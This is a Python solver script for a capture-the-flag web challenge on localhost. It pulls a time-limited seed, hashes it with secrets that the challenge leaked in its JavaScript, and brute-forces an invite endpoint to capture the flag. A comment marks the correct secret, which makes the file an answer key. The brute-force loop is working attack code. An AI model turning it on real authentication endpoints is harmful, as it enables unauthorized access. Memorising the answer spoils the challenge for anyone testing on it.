#!/usr/bin/env python3
"""
Automated solver for NOISY_ECHIDNA Division 5 Redux Challenge
Demonstrates information disclosure and brute force exploitation
"""

import requests
import hashlib
import sys
import time

# Configuration
BASE_URL = "http://localhost:5000"

# List of possible secrets (discovered from /static/js/challenge.js)
CHALLENGE_SECRETS = [
    "division5-echidna-research-2024",
    "noisy-echidna-graduate-program",
    "offensive-security-screening-key",
    "monotreme-conservation-password",
    "australian-wildlife-institute-pw",
    "tachyglossus-aculeatus-auth-key",
    "field-research-verification-code",
    "brisbane-office-access-2024",
    "baseline-clearance-required-pw",
    "graduate-specialist-program-key",
    "penetration-testing-candidate-auth",
    "security-assessment-portal-pw",
    "vulnerability-research-team-key",
    "red-team-operations-access-code",
    "threat-intelligence-platform-pw",
    "incident-response-password-2024",
    "security-operations-center-key",
    "digital-forensics-access-code",
    "malware-analysis-portal-pw",
    "network-security-assessment-key",
    "application-security-testing-pw",
    "cloud-security-assessment-code",
    "infrastructure-testing-password",
    "social-engineering-defense-key",
    "physical-security-audit-pw",
    "secure-code-review-access",
    "compliance-audit-portal-key",
    "risk-assessment-framework-pw",
    "security-awareness-training-code",
    "cryptographic-implementation-key",
    "authentication-bypass-testing-pw",
    "authorization-control-audit-key",
    "session-management-review-code",
    "input-validation-testing-pw",
    "output-encoding-verification-key",
    "error-handling-audit-code",
    "logging-monitoring-review-pw",
    "api-security-testing-key",
    "mobile-application-security-pw",
    "web-application-firewall-code",
    "intrusion-detection-system-key",
    "division5-super-secret-key-that-is-very-secret",  # The actual secret!
    "security-information-event-mgmt",
    "vulnerability-management-platform",
    "patch-management-system-pw",
    # ... (truncated for brevity in solve script)
]

class Colors:
    HEADER = '\033[95m'
    BLUE = '\033[94m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    END = '\033[0m'
    BOLD = '\033[1m'

def print_banner():
    banner = """
    ╔════════════════════════════════════════════╗
    ║   NOISY_ECHIDNA Division 5 Redux           ║
    ║   Information Disclosure Exploit           ║
    ╚════════════════════════════════════════════╝
    """
    print(Colors.HEADER + banner + Colors.END)

def log_info(msg):
    print(f"{Colors.BLUE}[*]{Colors.END} {msg}")

def log_success(msg):
    print(f"{Colors.GREEN}[+]{Colors.END} {msg}")

def log_warning(msg):
    print(f"{Colors.YELLOW}[!]{Colors.END} {msg}")

def log_error(msg):
    print(f"{Colors.RED}[-]{Colors.END} {msg}")

def get_seed():
    """Step 1: Request a seed from the API"""
    log_info("Requesting seed from /api/seed...")
    try:
        response = requests.get(f"{BASE_URL}/api/seed", timeout=10)
        if response.status_code == 200:
            data = response.json()
            log_success(f"Received seed: {data['seed']}")
            log_info(f"Expires at: {data['expiresAt']}")
            log_info(f"Hint: {data.get('hint', 'N/A')}")
            return data['seed']
        else:
            log_error(f"Failed to get seed: {response.status_code}")
            return None
    except Exception as e:
        log_error(f"Error getting seed: {e}")
        return None

def compute_hash(seed, secret):
    """Compute MD5(reverse(seed) + secret)"""
    reversed_seed = seed[::-1]
    combined = reversed_seed + secret
    return hashlib.md5(combined.encode('utf-8')).hexdigest()

def try_invite(seed, code):
    """Submit invite code to the API"""
    try:
        response = requests.post(
            f"{BASE_URL}/api/invite",
            json={"seed": seed, "code": code},
            timeout=10
        )
        return response
    except Exception as e:
        log_error(f"Error submitting invite: {e}")
        return None

def exploit():
    """Main exploitation routine"""
    print_banner()
    
    # Step 1: Reconnaissance
    log_info("Step 1: Reconnaissance")
    log_warning("In a real scenario, we would:")
    log_warning("  1. Visit http://localhost:5000")
    log_warning("  2. View page source (Ctrl+U)")
    log_warning("  3. Notice: <script src='/static/js/challenge.js'></script>")
    log_warning("  4. Fetch /static/js/challenge.js")
    log_warning("  5. Discover CHALLENGE_SECRETS array with 100 passwords")
    print()
    
    # Step 2: Get seed
    log_info("Step 2: Obtaining time-limited seed")
    seed = get_seed()
    if not seed:
        log_error("Failed to obtain seed. Exiting.")
        sys.exit(1)
    print()
    
    # Step 3: Brute force
    log_info("Step 3: Brute forcing with discovered secrets")
    log_info(f"Testing {len(CHALLENGE_SECRETS)} possible secrets...")
    print()
    
    start_time = time.time()
    
    for i, secret in enumerate(CHALLENGE_SECRETS, 1):
        code = compute_hash(seed, secret)
        
        if i % 10 == 0:
            log_info(f"Tested {i}/{len(CHALLENGE_SECRETS)} secrets...")
        
        response = try_invite(seed, code)
        
        if response and response.status_code == 200:
            elapsed = time.time() - start_time
            print()
            log_success("═" * 50)
            log_success(f"SUCCESS! Found correct secret at position {i}")
            log_success(f"Secret: {secret}")
            log_success(f"Time taken: {elapsed:.2f} seconds")
            log_success("═" * 50)
            print()
            
            data = response.json()
            print(f"{Colors.GREEN}{Colors.BOLD}🎯 FLAG CAPTURED:{Colors.END}")
            print(f"{Colors.GREEN}{Colors.BOLD}   {data.get('flag', 'FLAG_NOT_FOUND')}{Colors.END}")
            print()
            log_success(f"Message: {data.get('message', 'N/A')}")
            print()
            return True
        
        elif response and response.status_code == 403 and "expired" in response.text.lower():
            log_error("Seed expired! Request a new seed and try again.")
            return False
    
    log_error("Brute force complete - no valid secret found.")
    return False

def main():
    """Entry point"""
    try:
        success = exploit()
        sys.exit(0 if success else 1)
    except KeyboardInterrupt:
        print(f"\n{Colors.YELLOW}[!] Interrupted by user{Colors.END}")
        sys.exit(1)
    except Exception as e:
        log_error(f"Unexpected error: {e}")
        sys.exit(1)

if __name__ == '__main__':
    main()
